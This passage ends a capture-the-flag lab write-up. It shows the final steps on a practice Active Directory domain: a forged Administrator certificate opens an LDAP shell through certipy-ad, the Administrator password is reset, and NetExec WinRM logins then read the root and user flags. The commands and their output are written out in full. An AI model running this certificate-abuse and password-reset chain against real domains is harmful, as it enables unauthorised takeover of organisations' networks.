`-ldap-shell` authenticates to LDAP using the certificate and drops into an interactive shell where commands like `change_password` can be run. `-ldap-scheme ldap` forces plain LDAP on port 389 rather than LDAPS. I prepared a command file that changed the `Administrator` password to `Syn7r0py!AD2026`, then passed it to `certipy-ad auth` with both flags.

```bash
printf 'change_password Administrator Syn7r0py!AD2026\nquit\n' > certipy-ldap.txt
certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.27.87 -ldap-shell -ldap-scheme ldap < certipy-ldap.txt
```

<pre>
[*] Certificate identities:
[*]     SAN UPN: 'Administrator@shadowgate.local'
[*]     Security Extension SID: 'S-1-5-21-2396436576-3267128377-3646372360-500'
[*] Connecting to 'ldap://10.0.27.87:389'
[*] Authenticated to '10.0.27.87' as: 'u:SHADOWGATE\\Administrator'
# Got User DN: CN=Administrator,CN=Users,DC=shadowgate,DC=local
Attempting to set new password of: Syn7r0py!AD2026
Password changed successfully!
</pre>

<p align="center">
  <img src="images/29-certipy-ldap-shell-admin-password.png" width="1100" alt="Certipy LDAP shell authenticating with administrator.pfx and changing the Administrator password">
  <br>
  <sub><i>Certipy: the LDAP shell authenticated with the forged certificate and reset the Administrator password.</i></sub>
</p>

I authenticated to WinRM as `Administrator` with the new password and read `C:\Users\Administrator\Desktop\root.txt`.

```bash
nxc winrm 10.0.27.87 -u Administrator -p 'Syn7r0py!AD2026' -d shadowgate.local -x "type C:\Users\Administrator\Desktop\root.txt"
```

<pre>
WINRM                    10.0.27.87      5985   SG-DC01          [+] shadowgate.local\Administrator:Syn7r0py!AD2026 (Pwn3d!)
WINRM                    10.0.27.87      5985   SG-DC01          <ROOT_FLAG_REDACTED>
</pre>

<p align="center">
  <img src="images/30-winrm-admin-root-flag.png" width="1200" alt="NetExec WinRM session as Administrator returning the root.txt flag">
  <br>
  <sub><i>NetExec: the Administrator WinRM session returned root.txt.</i></sub>
</p>

The root flag was `<ROOT_FLAG_REDACTED>`. For a final verification I read both flags again with their respective accounts.

```bash
nxc winrm 10.0.27.87 -u oscar.m -p 'Syn7r0py!AD2026' -d shadowgate.local -x "type C:\Users\oscar.m\Desktop\user.txt"
nxc winrm 10.0.27.87 -u Administrator -p 'Syn7r0py!AD2026' -d shadowgate.local -x "type C:\Users\Administrator\Desktop\root.txt"
```

<pre>
user.txt: <USER_FLAG_REDACTED>
root.txt: <ROOT_FLAG_REDACTED>
</pre>

<p align="center">
  <img src="images/31-final-user-and-root-flags.png" width="1400" alt="Final verification showing the user.txt flag read as oscar.m and the root.txt flag read as Administrator">
  <br>
  <sub><i>Final verification: user.txt read as oscar.m and root.txt read as Administrator.</i></sub>
</p>

That completed the chain from the unauthenticated upload portal to domain Administrator access and both flags.
